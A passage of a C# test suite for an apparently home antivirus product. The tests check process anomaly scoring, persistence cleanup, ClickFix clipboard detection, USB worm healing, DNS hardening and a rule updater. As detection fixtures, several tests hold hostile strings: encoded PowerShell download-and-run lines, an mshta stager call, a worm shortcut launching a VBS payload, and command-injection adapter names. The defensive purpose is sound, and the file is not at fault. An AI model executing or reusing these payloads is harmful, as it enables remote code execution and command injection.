            // Cleanup removes decoy cleanly
            shield.CleanupCanaryDecoyFiles();
            Assert.False(File.Exists(deployed[0].CanaryFilePath));
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 35. v2.0.0 LIVE PROCESS GUARD, AUTHENTICODE OS SAFETY & PERSISTENCE CLEANER
    // =========================================================================
    [Fact]
    public async Task Test35_V2ProcessGuard_AuthenticodeOsSafety_And_PersistenceAuditorBackupDisable()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test35_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            // 1. Live Process Guard flags Office -> PowerShell encoded parent-child anomaly & unsigned %TEMP% binary
            var anomaly = LiveRunningProcessGuard.EvaluateProcessDescriptor(
                processId: 9999,
                processName: "powershell.exe",
                executablePath: @"C:\Users\User\AppData\Local\Temp\dropper.exe",
                parentProcessName: "WINWORD.EXE",
                commandLine: "powershell.exe -w hidden -enc SQBFAFgA",
                isSigned: false,
                isProtectedSystem: false);
            Assert.True(anomaly.RiskScore0To100 >= 85);
            Assert.Equal("CRITICAL", anomaly.Severity);
            Assert.True(anomaly.CanTerminateAndQuarantine);

            // 2. Protected Windows OS processes & system paths can NEVER be terminated or quarantined
            Assert.True(AuthenticodeSignatureVerifier.IsProtectedProcessName("lsass.exe"));
            Assert.True(AuthenticodeSignatureVerifier.IsProtectedProcessName("MsMpEng.exe"));
            Assert.True(AuthenticodeSignatureVerifier.IsProtectedSystemPath(@"C:\Windows\System32\svchost.exe"));

            var qMgr = new QuarantineManager(Path.Combine(tempRoot, "Quarantine"));
            await Assert.ThrowsAsync<InvalidOperationException>(async () =>
                await LiveRunningProcessGuard.TerminateAndQuarantineProcessAsync(
                    4, @"C:\Windows\System32\svchost.exe", qMgr, userConfirmed: true));

            // 3. Persistence Auditor scores malicious startup script & creates JSON backup before disabling
            string startupFile = Path.Combine(tempRoot, "evil_startup.vbs");
            await File.WriteAllTextAsync(startupFile, "CreateObject(\"WScript.Shell\").Run \"powershell -enc AAAA\"");

            var audited = WindowsPersistenceAuditor.EvaluatePersistenceEntry(
                sourceType: "STARTUP_FOLDER",
                location: tempRoot,
                entryName: "evil_startup.vbs",
                commandOrTarget: startupFile);
            Assert.True(audited.RiskScore0To100 >= 35);
            Assert.False(audited.IsProtectedMicrosoftEntry);

            string backupDir = Path.Combine(tempRoot, "PersistenceBackups");
            var (disabled, backupFilePath, _) = await WindowsPersistenceAuditor.BackupAndDisablePersistenceEntryAsync(
                audited, backupDir, userConfirmed: true);
            Assert.True(disabled);
            Assert.True(File.Exists(backupFilePath));
            Assert.False(File.Exists(startupFile));
            Assert.True(File.Exists(startupFile + ".kp_disabled"));
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 36. v2.0.0 ANTI-PHISHING, DOUBLE-EXTENSION BLOCKER, FIREWALL & WI-FI AUDITOR
    // =========================================================================
    [Fact]
    public async Task Test36_V2AntiPhishing_DoubleExtensionDownloads_FirewallRuleBuilder_And_HomeWifiArpAuditor()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test36_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            var webGuard = new NativeMessagingDownloadGuard();

            // 1. Strengthened anti-phishing URL heuristics (punycode + risky TLD credential-harvesting)
            var punyResult = webGuard.EvaluateUrl("https://xn--pypal-4ve.com/signin");
            Assert.True(punyResult.ShouldWarnBeforeNavigation);
            var riskyTldPhish = webGuard.EvaluateUrl("https://secure-bank-verify.xyz/login");
            Assert.True(riskyTldPhish.ShouldWarnBeforeNavigation);

            // 2. Risky double-extension download blocker (.pdf.exe, .jpg.scr, .doc.vbs, .zip.lnk)
            Assert.True(NativeMessagingDownloadGuard.HasRiskyDoubleExtension("Invoice_2026.pdf.exe"));
            Assert.True(NativeMessagingDownloadGuard.HasRiskyDoubleExtension("Photo.jpg.scr"));
            Assert.True(NativeMessagingDownloadGuard.HasRiskyDoubleExtension("Contract.doc.vbs"));
            Assert.True(NativeMessagingDownloadGuard.HasRiskyDoubleExtension("Archive.zip.lnk"));
            Assert.False(NativeMessagingDownloadGuard.HasRiskyDoubleExtension("Quarterly_Report.pdf"));

            string doubleExtFile = Path.Combine(tempRoot, "Receipt.pdf.exe");
            await File.WriteAllTextAsync(doubleExtFile, "benign test content with deceptive double extension");
            var dlVerdict = await webGuard.EvaluateBrowserDownloadAsync(new BrowserDownloadEventPayload(
                DownloadId: "dl-404",
                DownloadUrl: "https://example.org/Receipt.pdf.exe",
                WebsiteDomain: "example.org",
                FileName: "Receipt.pdf.exe",
                LocalFilePath: doubleExtFile,
                BrowserState: "complete",
                BrowserDangerSignal: "safe",
                MimeType: "application/octet-stream",
                TimestampUtc: DateTimeOffset.UtcNow));
            Assert.Equal(DownloadScanStatus.Suspicious, dlVerdict.Status);
            Assert.True(dlVerdict.ExecutionPrevented);

            // 3. Windows Firewall outbound block rule builder (blocks unsigned exe, refuses OS system binary)
            string testApp = Path.Combine(tempRoot, "untrusted_client.exe");
            await File.WriteAllBytesAsync(testApp, new byte[] { 0x4D, 0x5A, 0x00, 0x00 });
            var (exe, args, ruleName) = ProcessNetworkConnectionMapper.BuildWindowsFirewallBlockCommand(testApp);
            Assert.Equal("netsh.exe", exe);
            Assert.Contains("advfirewall firewall add rule", args);
            Assert.Contains("dir=out action=block", args);
            Assert.StartsWith("KIRON_PROHORI_BLOCK_OUT_", ruleName);

            Assert.Throws<InvalidOperationException>(() =>
                ProcessNetworkConnectionMapper.BuildWindowsFirewallBlockCommand(@"C:\Windows\System32\svchost.exe"));

            // 4. Home Wi-Fi & Router ARP parser
            string sampleArp = "Interface: 192.168.1.25 --- 0x4\n  192.168.1.1           aa-bb-cc-dd-ee-01     dynamic\n  192.168.1.42          11-22-33-44-55-66     dynamic\n  192.168.1.255         ff-ff-ff-ff-ff-ff     static\n";
            var devices = HomeWifiAndRouterAuditor.ParseArpTableOutput(sampleArp);
            Assert.Equal(2, devices.Count);
            Assert.Equal("192.168.1.1", devices[0].IpAddress);
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 37. v2.0.0 LIVE WEBCAM & MICROPHONE PRIVACY MONITOR (LastUsedTimeStop == 0)
    // =========================================================================
    [Fact]
    public void Test37_V2LiveWebcamAndMicrophoneMonitor_ReportsActiveHardwareConsumers()
    {
        var privacyMonitor = new PrivacyProtectionMonitor();
        var simulatedSnapshot = new CameraMicPrivacySnapshot(
            CameraMonitoringState: SuiteFeatureState.Enabled,
            MicrophoneMonitoringState: SuiteFeatureState.Enabled,
            GlobalCameraConsent: "Allow",
            GlobalMicrophoneConsent: "Allow",
            ApplicationPermissions: new[]
            {
                new DevicePermissionAppEntry("Webcam", @"C:\Apps\VideoCall.exe", "Allow", IsCurrentlyActive: true, @"ConsentStore\webcam\NonPackaged\VideoCall"),
                new DevicePermissionAppEntry("Microphone", @"C:\Apps\Recorder.exe", "Allow", IsCurrentlyActive: false, @"ConsentStore\microphone\NonPackaged\Recorder"),
                new DevicePermissionAppEntry("Microphone", @"C:\Temp\UnknownApp.exe", "Allow", IsCurrentlyActive: true, @"ConsentStore\microphone\NonPackaged\UnknownApp")
            },
            LimitationDisclosure: PrivacyProtectionMonitor.LimitationDisclosure,
            CapturedAtUtc: DateTimeOffset.UtcNow);

        var alerts = privacyMonitor.GetActiveWebcamAndMicAlerts(simulatedSnapshot);
        Assert.Equal(2, alerts.Count);
        Assert.Contains(alerts, a => a.DeviceCategory == "Webcam" && a.ApplicationId.Contains("VideoCall.exe"));
        Assert.Contains(alerts, a => a.DeviceCategory == "Microphone" && a.ApplicationId.Contains("UnknownApp.exe"));
    }

    // =========================================================================
    // 38. v2.0.0 REAL 3-PASS DoD 5220.22-M SECURE FILE SHREDDER
    // =========================================================================
    [Fact]
    public async Task Test38_V2SecureFileShredder_Executes3PassDodOverwrite_BlocksOsPaths_AndRequiresConfirmation()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test38_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            string secretFile = Path.Combine(tempRoot, "confidential_keys.txt");
            await File.WriteAllTextAsync(secretFile, new string('S', 4096));

            // Must refuse without explicit user confirmation
            await Assert.ThrowsAsync<InvalidOperationException>(async () =>
                await SecureFileShredder.ShredFile3PassDodAsync(secretFile, userConfirmed: false));
            Assert.True(File.Exists(secretFile));

            // Must refuse protected Windows OS paths even with user confirmation
            await Assert.ThrowsAsync<InvalidOperationException>(async () =>
                await SecureFileShredder.ShredFile3PassDodAsync(@"C:\Windows\System32\kernel32.dll", userConfirmed: true));

            // Executes genuine 3-pass DoD 5220.22-M overwrite and permanently deletes file
            var result = await SecureFileShredder.ShredFile3PassDodAsync(secretFile, userConfirmed: true);
            Assert.Equal(3, result.PassesCompleted);
            Assert.Equal(4096, result.OriginalBytesOverwritten);
            Assert.True(result.DeletedPermanently);
            Assert.False(File.Exists(secretFile));
            Assert.Contains("DoD 5220.22-M", result.StandardApplied);
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 39. v2.0.0 AUTO-NEUTRALIZE GUARD & STRICT WINDOWS OS BINARY SAFETY
    // =========================================================================
    [Fact]
    public async Task Test39_V2AutoNeutralizeGuard_QuarantinesConfirmedThreat_AndBlocksProtectedOsBinaries()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test39_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            var qMgr = new QuarantineManager(Path.Combine(tempRoot, "Vault"));
            var guard = new AutoNeutralizeGuard { IsAutoNeutralizeEnabled = true };

            // 1. Confirmed EICAR threat is auto-neutralized into encrypted .kpq vault
            string eicarPath = Path.Combine(tempRoot, "auto_eicar.txt");
            await File.WriteAllTextAsync(eicarPath, BuildEicarString());
            var pipeline = new ModularScanPipeline();
            var scan = await pipeline.ScanSingleFileAsync(eicarPath);
            var eicarFinding = Assert.Single(scan.Findings);

            var res = await guard.TryNeutralizeThreatAsync(eicarFinding, qMgr, isConfirmedOrUsbThreat: true);
            Assert.True(res.Neutralized);
            Assert.True(res.Quarantined);
            Assert.False(res.BlockedByOsSafetyGuard);
            Assert.False(File.Exists(eicarPath));

            // 2. Protected Windows OS path is STRICTLY refused
            var osFinding = eicarFinding with { FilePath = @"C:\Windows\System32\svchost.exe", FileName = "svchost.exe" };
            var osRes = await guard.TryNeutralizeThreatAsync(osFinding, qMgr, isConfirmedOrUsbThreat: true);
            Assert.False(osRes.Neutralized);
            Assert.True(osRes.BlockedByOsSafetyGuard);
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 40. v2.0.0 USB AUTO-HEAL (QUARANTINE .LNK + UNHIDE FOLDERS) & USB VACCINE
    // =========================================================================
    [Fact]
    public async Task Test40_V2UsbAutoHealAndVaccine_QuarantinesShortcutWorm_UnhidesFolders_AndVaccinatesDrive()
    {
        var tempUsb = Path.Combine(Path.GetTempPath(), $"kp_test40_usb_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempUsb);

        try
        {
            // Simulated USB shortcut worm (.lnk) + hidden user folder
            string lnkWorm = Path.Combine(tempUsb, "MyDocs.lnk");
            await File.WriteAllTextAsync(lnkWorm, "LNK_SIM cmd.exe /c start payload.vbs");

            string hiddenUserDir = Path.Combine(tempUsb, "FamilyPhotos");
            Directory.CreateDirectory(hiddenUserDir);
            new DirectoryInfo(hiddenUserDir).Attributes |= FileAttributes.Hidden;

            var pipeline = new ModularScanPipeline();
            var qMgr = new QuarantineManager(Path.Combine(Path.GetTempPath(), $"kp_test40_q_{Guid.NewGuid():N}"));

            var healReport = await UsbAutoHealAndVaccineGuard.ScanAndAutoHealUsbDriveAsync(
                tempUsb, pipeline, qMgr, autoQuarantineThreats: true);

            Assert.True(healReport.ThreatsDetected >= 1);
            Assert.True(healReport.ThreatsQuarantined >= 1);
            Assert.False(File.Exists(lnkWorm));
            Assert.Contains(hiddenUserDir, healReport.UnhiddenUserFolders);
            Assert.Equal(0, (int)(new DirectoryInfo(hiddenUserDir).Attributes & FileAttributes.Hidden));

            // Vaccinate USB drive with protected autorun.inf guard folder & verify clean removal
            var vaccine = UsbAutoHealAndVaccineGuard.VaccinateUsbDrive(tempUsb);
            Assert.True(vaccine.IsVaccinated);
            Assert.True(UsbAutoHealAndVaccineGuard.IsUsbDriveVaccinated(tempUsb));
            Assert.True(Directory.Exists(Path.Combine(tempUsb, "autorun.inf")));

            Assert.True(UsbAutoHealAndVaccineGuard.RemoveUsbVaccine(tempUsb));
            Assert.False(UsbAutoHealAndVaccineGuard.IsUsbDriveVaccinated(tempUsb));
        }
        finally
        {
            UsbAutoHealAndVaccineGuard.RemoveUsbVaccine(tempUsb);
            Directory.Delete(tempUsb, recursive: true);
        }
    }

    // =========================================================================
    // 41. v2.0.0 REVERSIBLE WINDOWS HOSTS MALWARE/PHISHING BLOCKER & RESTORE
    // =========================================================================
    [Fact]
    public async Task Test41_V2WindowsHostsBlocker_AppliesManagedBlock_PreservesUserEntries_AndRestoresBackup()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test41_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            string fakeHosts = Path.Combine(tempRoot, "hosts");
            string originalHosts = "# Local hosts\n127.0.0.1 localhost\n127.0.0.1 dev.local\n";
            await File.WriteAllTextAsync(fakeHosts, originalHosts);

            var blocker = new WindowsHostsMalwareBlocker(fakeHosts);
            var statusBefore = blocker.GetStatus();
            Assert.False(statusBefore.IsProtectionActive);

            var statusAfter = await blocker.ApplyMalwareBlockListAsync(userConfirmed: true);
            Assert.True(statusAfter.IsProtectionActive);
            Assert.True(statusAfter.HasBackupFile);
            Assert.Equal(WindowsHostsMalwareBlocker.DefaultMaliciousPhishingDomains.Count, statusAfter.ManagedBlockedDomainCount);

            string updatedText = await File.ReadAllTextAsync(fakeHosts);
            Assert.Contains("127.0.0.1 dev.local", updatedText);
            Assert.Contains("0.0.0.0 phishing-login-verify.kiron-test.invalid", updatedText);
            var parsedDomains = WindowsHostsMalwareBlocker.ParseManagedBlockedDomains(updatedText);
            Assert.Contains("phishing-login-verify.kiron-test.invalid", parsedDomains);

            // One-click restore returns exact original hosts content
            var restoredStatus = await blocker.RemoveManagedBlockOrRestoreAsync(restoreOriginalBackup: true);
            Assert.False(restoredStatus.IsProtectionActive);
            Assert.Equal(originalHosts, await File.ReadAllTextAsync(fakeHosts));
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 42. v2.0.0 CLIPBOARD CLICKFIX GUARD & SYSTEM SECURITY HARDENING AUDITOR
    // =========================================================================
    [Fact]
    public void Test42_V2ClipboardClickFixGuard_And_SystemSecurityHardeningAuditor()
    {
        // 1. ClickFix fake-CAPTCHA PowerShell & MSHTA attacks flagged critically
        var psAttack = ClipboardClickFixGuard.InspectClipboardText("powershell.exe -w hidden -enc SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcAA6AC8ALwBlAHYAaQBsACkA");
        Assert.True(psAttack.IsSuspicious);
        Assert.Equal("CRITICAL", psAttack.Severity);
        Assert.True(psAttack.RecommendClearClipboard);

        var mshtaAttack = ClipboardClickFixGuard.InspectClipboardText("mshta https://captcha-verify.invalid/stage.hta");
        Assert.True(mshtaAttack.IsSuspicious);
        Assert.Equal("CLICKFIX_MSHTA_PAYLOAD", mshtaAttack.Category);

        // 2. Normal user text stays completely clean
        var cleanText = ClipboardClickFixGuard.InspectClipboardText("Meeting notes for Q2 product launch at 3:00 PM.");
        Assert.False(cleanText.IsSuspicious);
        Assert.Equal("CLEAN", cleanText.Severity);

        // 3. System Security Hardening Auditor returns structured checks cleanly
        var auditor = new SystemSecurityHardeningAuditor();
        var checks = auditor.RunHardeningAudit();
        Assert.Equal(4, checks.Count);
        Assert.Contains(checks, c => c.CheckId == "HARDEN-FILE-EXT");
        Assert.Contains(checks, c => c.CheckId == "HARDEN-USB-AUTORUN");
        Assert.Contains(checks, c => c.CheckId == "HARDEN-DEFENDER-COEXIST");
        Assert.Contains(checks, c => c.CheckId == "HARDEN-UAC");
    }

    // =========================================================================
    // 43. ZERO-LAG / ANTI-HANG PERFORMANCE ENGINE (BELOWNORMAL, 64KB, PARALLELISM, AUTO-THROTTLE)
    // =========================================================================
    [Fact]
    public async Task Test43_ZeroLagPerformanceEngine_BelowNormalBackground_ControlledParallelism_AndAutoThrottle()
    {
        Assert.Equal(65536, PerformanceProtectionGuard.StreamingBufferSizeBytes);
        Assert.Equal(Math.Max(1, Environment.ProcessorCount / 2), PerformanceProtectionGuard.RecommendedMaxDegreeOfParallelism);

        var guard = new PerformanceProtectionGuard();
        guard.SetThrottleProfile(ScanThrottleProfile.BalancedDefault);
        Assert.Equal(PerformanceProtectionGuard.RecommendedMaxDegreeOfParallelism, guard.ComputeEffectiveParallelism());

        // Fullscreen or high CPU load automatically scales concurrency down to 1 worker
        guard.IsFullscreenAppSimulated = true;
        guard.RefreshAdaptiveLoadStateIfDue(force: true);
        Assert.True(guard.IsFullscreenAutoThrottleActive);
        Assert.Equal(1, guard.ComputeEffectiveParallelism());

        guard.IsFullscreenAppSimulated = false;
        guard.IsSystemUnderHeavyLoadSimulated = true;
        guard.RefreshAdaptiveLoadStateIfDue(force: true);
        Assert.True(guard.IsHighCpuLoadDetected);
        Assert.Equal(1, guard.ComputeEffectiveParallelism());

        // Verify background execution runs off caller thread and completes cleanly
        var captured = await PerformanceProtectionGuard.RunBelowNormalBackgroundAsync(() =>
        {
            return (Thread.CurrentThread.IsThreadPoolThread, Thread.CurrentThread.Priority);
        });
        Assert.True(captured.IsThreadPoolThread);

        // Verify off-UI-thread process/memory inspection protects critical OS processes
        var memInspector = new ProcessAndMemorySecurityInspector();
        var procEntries = await memInspector.InspectRunningProcessesAsync(maxEntries: 10);
        Assert.NotNull(procEntries);
    }

    // =========================================================================
    // 44. LIVE SILENT AUTO-UPDATER (HTTP ETAG 304, SHA-256 IN-MEMORY RULES, NEW .EXE ALERT, OFFLINE FALLBACK)
    // =========================================================================
    [Fact]
    public async Task Test44_LiveSilentAutoUpdater_ETag304_Sha256InMemoryRules_NewExeNotification_AndOfflineFallback()
    {
        var tempDir = Path.Combine(Path.GetTempPath(), $"kp_test44_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);

        try
        {
            Assert.Equal(TimeSpan.FromMinutes(30), LiveSilentAutoUpdater.DefaultCheckInterval);

            var pipeline = new ModularScanPipeline();
            var bundleObj = new GitHubThreatDefinitionBundle(
                BundleVersion: "2026.12.08-live",
                MalwareSha256Hashes: new[] { "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" },
                CustomYaraRules: new[]
                {
                    new YaraStyleCustomRule(
                        RuleId: "LIVE-ETAG-001",
                        DetectionName: "YaraRule.LiveETag.VerifiedDropper",
                        Severity: ThreatSeverity.High,
                        RequiredLiterals: new[] { "KIRON_LIVE_ETAG_TEST_MARKER_9911" },
                        Description: "Dynamically loaded in-memory rule via SHA-256 verified ETag updater.",
                        RiskScore0To100: 91)
                });

            byte[] bundleBytes = System.Text.Json.JsonSerializer.SerializeToUtf8Bytes(bundleObj);
            string bundleSha256 = Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(bundleBytes)).ToLowerInvariant();

            var manifestObj = new GitHubThreatDefinitionManifest(
                SchemaVersion: "2.0",
                ManifestVersion: "2026.12.08-live",
                ReleasedAtUtc: DateTimeOffset.UtcNow,
                PublisherIdentity: SecureUpdateManager.TrustedPublisherIdentity,
                DownloadUrl: "https://raw.githubusercontent.com/fenibdnew/KIRON-PROHORI/main/threat-definitions/rules.json",
                RulesPayloadSha256: bundleSha256,
                Rsa2048SignatureBase64: "SIGNED_MANIFEST");

            string manifestJson = System.Text.Json.JsonSerializer.Serialize(manifestObj);
            string releaseJson = "{\"tag_name\":\"v2.1.0\",\"assets\":[{\"name\":\"KIRON-PROHORI-Setup-x64.exe\",\"browser_download_url\":\"https://github.com/fenibdnew/KIRON-PROHORI/releases/download/v2.1.0/KIRON-PROHORI-Setup-x64.exe\"}]}";

            bool simulateOffline = false;
            var stubHandler = new StubHttpMessageHandler(req =>
            {
                if (simulateOffline)
                {
                    throw new System.Net.Http.HttpRequestException("Simulated offline network");
                }

                string url = req.RequestUri?.ToString() ?? string.Empty;
                string? ifNoneMatch = req.Headers.TryGetValues("If-None-Match", out var vals) ? vals.FirstOrDefault() : null;

                if (url.EndsWith("latest-manifest.json", StringComparison.OrdinalIgnoreCase))
                {
                    if (ifNoneMatch == "\"etag-def-v1\"")
                    {
                        return new System.Net.Http.HttpResponseMessage(System.Net.HttpStatusCode.NotModified);
                    }
                    var resp = new System.Net.Http.HttpResponseMessage(System.Net.HttpStatusCode.OK)
                    {
                        Content = new StringContent(manifestJson, Encoding.UTF8, "application/json")
                    };
                    resp.Headers.ETag = new System.Net.Http.Headers.EntityTagHeaderValue("\"etag-def-v1\"");
                    return resp;
                }

                if (url.EndsWith("rules.json", StringComparison.OrdinalIgnoreCase))
                {
                    return new System.Net.Http.HttpResponseMessage(System.Net.HttpStatusCode.OK)
                    {
                        Content = new ByteArrayContent(bundleBytes)
                    };
                }

                if (url.EndsWith("releases/latest", StringComparison.OrdinalIgnoreCase))
                {
                    if (ifNoneMatch == "\"etag-rel-v210\"")
                    {
                        return new System.Net.Http.HttpResponseMessage(System.Net.HttpStatusCode.NotModified);
                    }
                    var resp = new System.Net.Http.HttpResponseMessage(System.Net.HttpStatusCode.OK)
                    {
                        Content = new StringContent(releaseJson, Encoding.UTF8, "application/json")
                    };
                    resp.Headers.ETag = new System.Net.Http.Headers.EntityTagHeaderValue("\"etag-rel-v210\"");
                    return resp;
                }

                return new System.Net.Http.HttpResponseMessage(System.Net.HttpStatusCode.NotFound);
            });

            using var updater = new LiveSilentAutoUpdater(
                pipeline,
                pipeline.NotificationManager,
                customStateDirectory: tempDir,
                customHttpHandler: stubHandler);

            string? notifiedVersion = null;
            updater.AppUpdateAvailable += (ver, _) => notifiedVersion = ver;

            // Cycle 1: 200 OK -> SHA-256 verified rules applied in memory + new v2.1.0 .exe detected & notified
            var cycle1 = await updater.RunSilentUpdateCycleAsync();
            Assert.False(cycle1.IsOfflineFallback);
            Assert.True(cycle1.DefinitionsAppliedInMemory);
            Assert.Equal(1, cycle1.AppliedSha256Count);
            Assert.Equal(1, cycle1.AppliedCustomYaraCount);
            Assert.True(cycle1.IsNewAppVersionAvailable);
            Assert.Equal("v2.1.0", cycle1.LatestAppVersion);
            Assert.Equal("v2.1.0", notifiedVersion);
            Assert.Contains(pipeline.NotificationManager.GetNotificationHistory(), n => n.EventHeading == "New App Version Available");

            // Verify in-memory hot-loaded YARA rule immediately catches matching file
            string sampleFile = Path.Combine(tempDir, "live_rule_sample.txt");
            await File.WriteAllTextAsync(sampleFile, "payload with KIRON_LIVE_ETAG_TEST_MARKER_9911 inside");
            var scanRes = await pipeline.ScanSingleFileAsync(sampleFile);
            Assert.Contains(scanRes.Findings, f => f.DetectionName == "YaraRule.LiveETag.VerifiedDropper");

            // Cycle 2: HTTP If-None-Match ETag returns 304 Not Modified -> zero bandwidth wasted
            var cycle2 = await updater.RunSilentUpdateCycleAsync();
            Assert.True(cycle2.DefinitionsNotModified304);
            Assert.True(cycle2.ReleaseNotModified304);
            Assert.Equal(304, cycle2.DefinitionsHttpStatusCode);
            Assert.Equal(304, cycle2.ReleaseHttpStatusCode);

            // Cycle 3: Instant offline fallback keeps local rules active with zero unhandled exceptions
            simulateOffline = true;
            var cycle3 = await updater.RunSilentUpdateCycleAsync();
            Assert.True(cycle3.IsOfflineFallback);
            Assert.Equal("2026.12.08-live", cycle3.AppliedDefinitionsVersion);
        }
        finally
        {
            Directory.Delete(tempDir, recursive: true);
        }
    }

    // =========================================================================
    // 45. ONE-CLICK SAFE DNS (1.1.1.2 / 9.9.9.9 / DHCP) & STARTUP IMPACT GUARD
    // =========================================================================
    [Fact]
    public async Task Test45_SafeDnsProtectionGuard_And_StartupImpactGuard_ProtectWindowsOsBinaries()
    {
        var tempDir = Path.Combine(Path.GetTempPath(), $"kp_test45_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);

        try
        {
            // 1. Safe DNS endpoints, profile classification, adapter sanitization, and backup persistence
            var cf = SafeDnsProtectionGuard.GetProviderEndpoints(SafeDnsProviderProfile.CloudflareMalwareBlocking);
            Assert.Equal("1.1.1.2", cf.PrimaryIpv4);
            Assert.Equal("1.0.0.2", cf.SecondaryIpv4);

            var q9 = SafeDnsProtectionGuard.GetProviderEndpoints(SafeDnsProviderProfile.Quad9MalwareBlocking);
            Assert.Equal("9.9.9.9", q9.PrimaryIpv4);
            Assert.Equal("149.112.112.112", q9.SecondaryIpv4);

            Assert.Equal(SafeDnsProviderProfile.CloudflareMalwareBlocking, SafeDnsProtectionGuard.ClassifyProfileFromDnsList(new[] { "1.1.1.2", "1.0.0.2" }));
            Assert.Equal(SafeDnsProviderProfile.Quad9MalwareBlocking, SafeDnsProtectionGuard.ClassifyProfileFromDnsList(new[] { "9.9.9.9" }));
            Assert.Equal(SafeDnsProviderProfile.AutomaticDhcp, SafeDnsProtectionGuard.ClassifyProfileFromDnsList(new[] { "192.168.1.1" }));

            // Reject command-injection characters in adapter name
            Assert.False(SafeDnsProtectionGuard.IsSafeAdapterName("Wi-Fi & calc.exe"));
            Assert.Throws<ArgumentException>(() => SafeDnsProtectionGuard.BuildNetshStaticDnsArguments("Wi-Fi; whoami", "1.1.1.2"));

            var staticArgs = SafeDnsProtectionGuard.BuildNetshStaticDnsArguments("Wi-Fi", "1.1.1.2");
            Assert.Contains("address=1.1.1.2", staticArgs);
            var dhcpArgs = SafeDnsProtectionGuard.BuildNetshRestoreDhcpArguments("Wi-Fi");
            Assert.Contains("source=dhcp", dhcpArgs);

            var dnsGuard = new SafeDnsProtectionGuard(tempDir);
            dnsGuard.SaveBackupSnapshot(new[]
            {
                new AdapterDnsSnapshot("Wi-Fi", "Wireless80211", new[] { "192.168.1.1" }, SafeDnsProviderProfile.AutomaticDhcp)
            });
            Assert.True(dnsGuard.HasSavedBackupSnapshot());

            // 2. Startup Impact Guard classifies High vs Low impact & strictly protects Windows OS binaries
            var protectedOsItem = WindowsPersistenceAuditor.EvaluatePersistenceEntry(
                "HKLM_RUN",
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
                "SecurityHealth",
                @"C:\Windows\System32\SecurityHealthSystray.exe");
            var osImpact = StartupImpactGuard.EvaluateStartupImpact(protectedOsItem);
            Assert.True(osImpact.IsProtectedSystemBinary);
            Assert.False(osImpact.CanSafelyDisable);

            var heavyStartupItem = WindowsPersistenceAuditor.EvaluatePersistenceEntry(
                "HKCU_RUN",
                @"Software\Microsoft\Windows\CurrentVersion\Run",
                "HeavyUpdater",
                @"C:\Users\Demo\AppData\Local\Temp\electron_updater.exe --sync");
            var heavyImpact = StartupImpactGuard.EvaluateStartupImpact(heavyStartupItem);
            Assert.Equal(StartupImpactLevel.High, heavyImpact.ImpactLevel);
            Assert.True(heavyImpact.CanSafelyDisable);
            Assert.True(heavyImpact.EstimatedBootDelayMs >= 900);

            var startupGuard = new StartupImpactGuard();
            var fullReport = await startupGuard.InspectStartupImpactAsync();
            Assert.NotNull(fullReport);
        }
        finally
        {
            Directory.Delete(tempDir, recursive: true);
        }
    }

    // =========================================================================
    // 46. TRANSPARENT LIVE AUTO-UPDATER HISTORY, RELATIVE TIME, DEFEATED FAMILIES & MANUAL CHECK
    // =========================================================================
    [Fact]
    public async Task Test46_LiveAutoUpdater_History_RelativeTime_DefeatedFamilies_AndManualCheck()
    {
        var tempDir = Path.Combine(Path.GetTempPath(), $"kp_test46_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);

        try
        {
            var baseUtc = new DateTimeOffset(2026, 12, 8, 12, 0, 0, TimeSpan.Zero);
            Assert.Equal("Updated 12 minutes ago", LiveSilentAutoUpdater.FormatRelativeTimestamp(baseUtc.AddMinutes(-12), baseUtc));
            Assert.Equal("15m ago", LiveSilentAutoUpdater.FormatCompactRelativeAge(baseUtc.AddMinutes(-15), baseUtc));
            Assert.Equal("Auto-Update Running", LiveSilentAutoUpdater.GetStatusStateLabel(LiveAutoUpdateState.AutoUpdateRunning));
            Assert.Equal("Up to Date", LiveSilentAutoUpdater.GetStatusStateLabel(LiveAutoUpdateState.UpToDate));
            Assert.Equal("Important Update Available", LiveSilentAutoUpdater.GetStatusStateLabel(LiveAutoUpdateState.ImportantUpdateAvailable));

            var pipeline = new ModularScanPipeline();
            var bundleObj = new GitHubThreatDefinitionBundle(
                BundleVersion: "2026.12.08-pack2",
                MalwareSha256Hashes: new[] { "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb" },
                CustomYaraRules: new[]
                {
                    new YaraStyleCustomRule(
                        RuleId: "LIVE-FAM-002",
                        DetectionName: "Trojan.ClickFix.ZeroDayDropper",
                        Severity: ThreatSeverity.High,
                        RequiredLiterals: new[] { "KIRON_CLICKFIX_MARKER_2026" },
                        Description: "New ClickFix dropper family.",
                        RiskScore0To100: 94)
                },
                DefeatedThreatFamilies: new[]
                {
                    "LummaC2 Clipboard Infostealer (2026 Variant)",
                    "USB Shortcut Worm (.lnk / VBS Dropper)"
                });

            byte[] bundleBytes = JsonSerializer.SerializeToUtf8Bytes(bundleObj);
